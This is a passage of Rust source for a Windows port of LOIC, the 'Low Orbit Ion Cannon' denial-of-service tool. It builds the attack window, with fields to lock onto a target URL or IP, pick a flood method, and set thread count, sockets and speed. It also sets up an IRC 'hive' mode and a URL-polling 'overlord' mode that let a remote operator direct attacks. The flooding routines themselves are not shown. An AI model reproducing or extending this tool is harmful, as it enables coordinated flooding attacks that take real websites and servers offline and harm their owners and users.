    let _ = b.add(main, "STATIC", "IRC server", w::SS_LEFT, 0, 502, 1, 58, 14, f);
    let _ = b.add(main, "EDIT", "", w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_HIVE_SERVER, 505, 15, 107, 20, f);
    let _ = b.add(main, "STATIC", "Port", w::SS_LEFT, 0, 615, 1, 26, 14, f);
    let _ = b.add(main, "EDIT", "6667", w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_HIVE_PORT, 618, 15, 53, 20, f);
    let _ = b.add(main, "STATIC", "Channel", w::SS_LEFT, 0, 674, 1, 46, 14, f);
    let _ = b.add(main, "EDIT", "#loic", w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_HIVE_CHANNEL, 677, 15, 77, 20, f);
    let _ = b.add(main, "STATIC", "Disconnected.", w::SS_LEFT, ID_IRC_STATUS, 760, 17, 210, 16, f);
    let _ = b.add(main, "EDIT", "", w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_OL_URL, 505, 39, 107, 20, f);
    let _ = b.add(main, "STATIC", "Interval:", w::SS_LEFT, 0, 680, 43, 45, 14, f);
    let _ = b.add(main, "EDIT", "30", w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_OL_TIME, 727, 39, 27, 20, f);
    let _ = b.add(main, "STATIC", "Disconnected.", w::SS_LEFT, ID_OL_STATUS, 760, 43, 210, 16, f);
    let up = b.add(
        main, "BUTTON", "Up?", w::BS_AUTOCHECKBOX | w::WS_TABSTOP, ID_OL_UP, 626, 40, 45, 18, f,
    );
    w::set_checked(up, true);

    // Group 1: select your target.
    let _ = b.add(gb1, "STATIC", "URL", w::SS_RIGHT, 0, 3, 23, 30, 14, f);
    let _ = b.add(gb1, "EDIT", "", w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_URL, 39, 20, 365, 20, f);
    let _ = b.add(gb1, "BUTTON", "Lock on", w::BS_OWNERDRAW | w::WS_TABSTOP, ID_LOCK_URL, 410, 19, 71, 22, f);
    let _ = b.add(gb1, "STATIC", "IP", w::SS_RIGHT, 0, 3, 50, 30, 14, f);
    let _ = b.add(gb1, "EDIT", "", w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_IP, 39, 48, 365, 20, f);
    let _ = b.add(gb1, "BUTTON", "Lock on", w::BS_OWNERDRAW | w::WS_TABSTOP, ID_LOCK_IP, 410, 46, 71, 22, f);

    // Group 2: selected target.
    let _ = b.add(
        gb2, "EDIT", "N O N E !",
        w::ES_CENTER | w::ES_READONLY, ID_TARGET, 6, 19, 746, 76, app.font_target,
    );

    // Group 3: attack options.
    let _ = b.add(gb3, "STATIC", "Timeout", w::SS_CENTER, 0, 6, 23, 50, 15, f);
    let _ = b.add(gb3, "EDIT", "30", w::ES_CENTER | w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_TIMEOUT, 6, 41, 50, 20, f);
    let _ = b.add(gb3, "STATIC", "HTTP Subsite", w::SS_CENTER, 0, 62, 21, 77, 17, f);
    let _ = b.add(gb3, "EDIT", "/", w::ES_CENTER | w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_SUBSITE, 63, 41, 259, 20, f);
    let _ = b.add(gb3, "BUTTON", "Append random chars to the URL", w::BS_AUTOCHECKBOX | w::WS_TABSTOP, ID_RANDOM, 138, 21, 187, 18, f);
    let _ = b.add(gb3, "STATIC", "TCP / UDP message", w::SS_CENTER, 0, 329, 21, 105, 16, f);
    let _ = b.add(gb3, "EDIT", "U dun goofed", w::ES_CENTER | w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_DATA, 330, 41, 312, 20, f);
    let _ = b.add(gb3, "BUTTON", "Append random chars to the message", w::BS_AUTOCHECKBOX | w::WS_TABSTOP, ID_MSGRANDOM, 437, 21, 212, 18, f);
    let _ = b.add(gb3, "BUTTON", "use GET", w::BS_AUTOCHECKBOX | w::WS_TABSTOP, ID_USEGET, 657, 23, 67, 18, f);
    let _ = b.add(gb3, "BUTTON", "use gZip", w::BS_AUTOCHECKBOX | w::WS_TABSTOP, ID_USEGZIP, 657, 44, 68, 18, f);
    let _ = b.add(gb3, "STATIC", "", w::SS_CENTERIMAGE, ID_SEP_OPTIONS, 6, 68, 746, 1, f);
    let _ = b.add(gb3, "EDIT", "80", w::ES_CENTER | w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_PORT, 6, 77, 60, 20, f);
    let _ = b.add(gb3, "STATIC", "Port", w::SS_CENTER, 0, 6, 101, 60, 15, f);
    let combo = b.add(
        gb3, "COMBOBOX", "",
        w::CBS_DROPDOWNLIST | w::CBS_OWNERDRAWFIXED | w::CBS_HASSTRINGS | w::WS_TABSTOP | w::WS_VSCROLL,
        ID_METHOD, 75, 76, 75, 22, f,
    );
    for m in METHODS {
        w::combo_add_string(combo, m);
    }
    w::combo_set_selection(combo, 0);
    let _ = b.add(gb3, "STATIC", "Method", w::SS_CENTER, 0, 75, 101, 75, 15, f);
    let _ = b.add(gb3, "EDIT", "10", w::ES_CENTER | w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_THREADS, 161, 77, 57, 20, f);
    let _ = b.add(gb3, "STATIC", "Threads", w::SS_CENTER, 0, 161, 101, 57, 15, f);
    let _ = b.add(gb3, "BUTTON", "Wait for reply", w::BS_AUTOCHECKBOX | w::WS_TABSTOP, ID_WAIT, 231, 79, 91, 18, f);
    let _ = b.add(gb3, "EDIT", "25", w::ES_CENTER | w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_SLSP, 343, 77, 57, 20, f);
    let _ = b.add(gb3, "STATIC", "Sockets / Thread", w::SS_CENTER, 0, 327, 102, 92, 15, f);
    let speed = b.add(
        gb3, "msctls_trackbar32", "",
        w::TBS_HORZ | w::TBS_AUTOTICKS | w::WS_TABSTOP | w::WS_CLIPSIBLINGS,
        ID_SPEED, 414, 72, 338, 45, 0,
    );
    unsafe {
        w::SendMessageW(speed, w::TBM_SETRANGEMIN, 0, 0);
        w::SendMessageW(speed, w::TBM_SETRANGEMAX, 1, 50);
        w::SendMessageW(speed, w::TBM_SETTICFREQ, 1, 0);
        w::SendMessageW(speed, w::TBM_SETPOS, 1, 0);
    }
    // Transparent custom speed label so the full text paints over the trackbar.
    let label_class = w::wide("LOIC_LABEL");
    let label_text = w::wide("<= faster     Speed     slower =>");
    let speed_label = b.add_ex(
        gb3, "LOIC_LABEL", "<= faster     Speed     slower =>",
        0, w::WS_EX_TRANSPARENT, ID_SPEED_LABEL, 362, 101, 390, 15, f,
    );
    let _ = (label_class, label_text, speed_label);
    unsafe {
        let sl = *b.controls.get(&ID_SPEED_LABEL).unwrap();
        w::SetWindowLongPtrW(sl, w::GWLP_USERDATA, app as *mut App as isize);
        w::SetWindowPos(sl, w::HWND_TOP, 0, 0, 0, 0, w::SWP_NOMOVE | w::SWP_NOSIZE | w::SWP_NOACTIVATE);
    }

    // Group 4: attack button.
    let _ = b.add(gb4, "BUTTON", ATTACK_TEXT, w::BS_OWNERDRAW | w::WS_TABSTOP, ID_ATTACK, 6, 19, 246, 50, app.font_attack);

    // Group 5: attack status.
    let stats = [
        (ID_STAT_IDLE, "Idle", 6),
        (ID_STAT_CONNECTING, "Connecting", 113),
        (ID_STAT_REQUESTING, "Requesting", 220),
        (ID_STAT_DOWNLOADING, "Downloading", 327),
        (ID_STAT_DOWNLOADED, "Downloaded", 434),
        (ID_STAT_REQUESTED, "Requested", 541),
        (ID_STAT_FAILED, "Failed", 648),
    ];
    for &(id, label, x) in &stats {
        let _ = b.add(gb5, "STATIC", label, w::SS_CENTER | w::SS_CENTERIMAGE, 0, x, 16, 101, 24, f);
        let _ = id;
    }
    let _ = b.add(gb5, "STATIC", "", w::SS_CENTERIMAGE, ID_SEP_STATUS, 6, 40, 746, 1, f);
    for &(id, _label, x) in &stats {
        let _ = b.add(gb5, "STATIC", "", w::SS_CENTER | w::SS_CENTERIMAGE, id, x, 41, 101, 24, f);
    }

    app.controls = b.controls;
    update_controls_for_method(app, 0);
}

/// Owns the LOIC main window and its GDI resources for the unified shell.
pub struct LoicWindow {
    pub hwnd: isize,
    app: Box<App>,
}

impl Drop for LoicWindow {
    fn drop(&mut self) {
        if let Some(mut a) = self.app.attack.take() {
            a.stop();
        }
        if let Some(h) = self.app.irc.take() {
            h.stop.store(true, Ordering::Relaxed);
        }
        self.app.overlord.enabled = false;
        self.app.overlord.rx = None;
        unsafe {
            for h in [
                self.app.bg_brush,
                self.app.edit_brush,
                self.app.btn_brush,
                self.app.azure_brush,
                self.app.blue_brush,
                self.app.shadow_brush,
                self.app.highlight_brush,
                self.app.btn_shadow_brush,
                self.app.black_brush,
                self.app.font_label,
                self.app.font_attack,
                self.app.font_target,
            ] {
                w::DeleteObject(h);
            }
        }
    }
}

/// Creates the LOIC window (hidden until the shell activates it).
pub fn create(
    hidden: bool,
    hive: bool,
    irc_server: &str,
    irc_port: &str,
    irc_channel: &str,
) -> Option<LoicWindow> {
    if !ensure_eula(hidden) {
        return None;
    }
    unsafe {
        let icc = w::INITCOMMONCONTROLSEX {
            dwSize: std::mem::size_of::<w::INITCOMMONCONTROLSEX>() as u32,
            dwICC: w::ICC_BAR_CLASSES | w::ICC_STANDARD_CLASSES,
        };
        w::InitCommonControlsEx(&icc);
    }
    let inst = unsafe { w::GetModuleHandleW(std::ptr::null()) };
    let class_name = w::wide("LOIC_RS_WINDOW_CLASS");
    let group_class = w::wide("LOIC_GROUPBOX");
    let label_class = w::wide("LOIC_LABEL");

    let bg_brush = unsafe { w::CreateSolidBrush(w::rgb(12, 24, 32)) };
    let edit_brush = unsafe { w::CreateSolidBrush(w::rgb(24, 48, 64)) };
    let btn_brush = unsafe { w::CreateSolidBrush(w::rgb(32, 64, 96)) };
    let azure_brush = unsafe { w::CreateSolidBrush(w::rgb(240, 255, 255)) };
    let blue_brush = unsafe { w::CreateSolidBrush(w::rgb(86, 150, 192)) };
    let shadow_brush = unsafe { w::CreateSolidBrush(w::rgb(9, 16, 21)) };
    let highlight_brush = unsafe { w::CreateSolidBrush(w::rgb(112, 159, 207)) };
    let btn_shadow_brush = unsafe { w::CreateSolidBrush(w::rgb(11, 21, 32)) };
    let black_brush = unsafe { w::CreateSolidBrush(w::rgb(0, 0, 0)) };

    let arial = w::wide("Arial");
    let make_font = |height: i32, weight: i32, italic: u32| unsafe {
        w::CreateFontW(
            height, 0, 0, 0, weight, italic, 0, 0, w::DEFAULT_CHARSET, 0, 0,
            w::DEFAULT_QUALITY, w::FF_DONTCARE, arial.as_ptr(),
        )
    };
    let font_label = make_font(-11, w::FW_NORMAL, 0);
    let font_attack = make_font(-16, w::FW_NORMAL, 0);
    let font_target = make_font(-60, w::FW_BOLD, 1);

    let big_icon = load_icon(0);
    let small_icon = load_icon(3);
    let wc = w::WNDCLASSEXW {
        cbSize: std::mem::size_of::<w::WNDCLASSEXW>() as u32,
        style: w::CS_HREDRAW | w::CS_VREDRAW,
        lpfnWndProc: Some(wndproc),
        cbClsExtra: 0,
        cbWndExtra: 0,
        hInstance: inst,
        hIcon: if big_icon != 0 {
            big_icon
        } else {
            unsafe { w::LoadIconW(0, w::IDI_APPLICATION as *const u16) }
        },
        hCursor: unsafe { w::LoadCursorW(0, w::IDC_ARROW as *const u16) },
        hbrBackground: bg_brush,
        lpszMenuName: std::ptr::null(),
        lpszClassName: class_name.as_ptr(),
        hIconSm: small_icon,
    };
    unsafe { w::RegisterClassExW(&wc) };

    let gbc = w::WNDCLASSEXW {
        cbSize: std::mem::size_of::<w::WNDCLASSEXW>() as u32,
        style: 0,
        lpfnWndProc: Some(group_proc),
        cbClsExtra: 0,
        cbWndExtra: 0,
        hInstance: inst,
        hIcon: 0,
        hCursor: unsafe { w::LoadCursorW(0, w::IDC_ARROW as *const u16) },
        hbrBackground: bg_brush,
        lpszMenuName: std::ptr::null(),
        lpszClassName: group_class.as_ptr(),
        hIconSm: 0,
    };
    unsafe { w::RegisterClassExW(&gbc) };

    let lbc = w::WNDCLASSEXW {
        cbSize: std::mem::size_of::<w::WNDCLASSEXW>() as u32,
        style: w::CS_HREDRAW | w::CS_VREDRAW,
        lpfnWndProc: Some(transparent_label_proc),
        cbClsExtra: 0,
        cbWndExtra: 0,
        hInstance: inst,
        hIcon: 0,
        hCursor: unsafe { w::LoadCursorW(0, w::IDC_ARROW as *const u16) },
        hbrBackground: 0,
        lpszMenuName: std::ptr::null(),
        lpszClassName: label_class.as_ptr(),
        hIconSm: 0,
    };
    unsafe { w::RegisterClassExW(&lbc) };

    let konami_unlocked = konami_path().exists();
    let title_text = if konami_unlocked {
        "Low Orbit Ion Cannon | When harpoons, air strikes and nukes fail | v. 2.9.9.99 | *UNLEASHED*"
    } else {
        "Low Orbit Ion Cannon | When harpoons, air strikes and nukes fail | v. 2.9.9.99"
    };
    let title = w::wide(title_text);
    let style = (w::WS_OVERLAPPEDWINDOW & !w::WS_MAXIMIZEBOX) | w::WS_CLIPCHILDREN;
    let menu = unsafe { crate::shell::build_menu() };
    let mut rc = w::RECT { left: 0, top: 0, right: 983, bottom: 486 };
    // bMenu = 1 reserves the unified Mode menu bar above the unchanged client area.
    unsafe { w::AdjustWindowRectEx(&mut rc, style, 1, 0) };
    let ww = rc.right - rc.left;
    let wh = rc.bottom - rc.top;
    let screen_w = unsafe { w::GetSystemMetrics(w::SM_CXSCREEN) };
    let screen_h = unsafe { w::GetSystemMetrics(w::SM_CYSCREEN) };
    let hwnd = unsafe {
        w::CreateWindowExW(
            0,
            class_name.as_ptr(),
            title.as_ptr(),
            style,
            (screen_w - ww) / 2,
            (screen_h - wh) / 2,
            ww,
            wh,
            0,
            menu,
            inst,
            std::ptr::null_mut(),
        )
    };
    if hwnd == 0 {
        return None;
    }
    let mut app = Box::new(App {
        hwnd,
        controls: HashMap::new(),
        bg_brush,
        edit_brush,
        btn_brush,
        azure_brush,
        blue_brush,
        shadow_brush,
        highlight_brush,
        btn_shadow_brush,
        black_brush,
        font_label,
        font_attack,
        font_target,
        target_ip: String::new(),
        target_host: String::new(),
        konami_unlocked,
        konami_pos: 0,
        attack: None,
        irc: None,
        overlord: OverlordRuntime {
            enabled: false,
            interval_ms: 30 * 60000,
            last_fetch: None,
            rx: None,
        },
        last_stats: Snapshot::default(),
    });
    unsafe { w::SetWindowLongPtrW(hwnd, w::GWLP_USERDATA, (&mut *app as *mut App) as isize) };
    build_ui(&mut app, inst);

    if !irc_server.is_empty() {
        w::set_window_text(ctrl(&app, ID_HIVE_SERVER), irc_server);
    }
    if !irc_port.is_empty() {
        w::set_window_text(ctrl(&app, ID_HIVE_PORT), irc_port);
    }
    if !irc_channel.is_empty() {
        w::set_window_text(ctrl(&app, ID_HIVE_CHANNEL), irc_channel);
    }
    if hive {
        set_radio(&app, ID_HIVE_ON);
        start_hive(&mut app);
    }
    let speed_label = ctrl(&app, ID_SPEED_LABEL);
    unsafe {
        w::InvalidateRect(speed_label, std::ptr::null(), 1);
        w::SetTimer(hwnd, ID_TIMER, 20, std::ptr::null_mut());
    }
    Some(LoicWindow { hwnd, app })
}
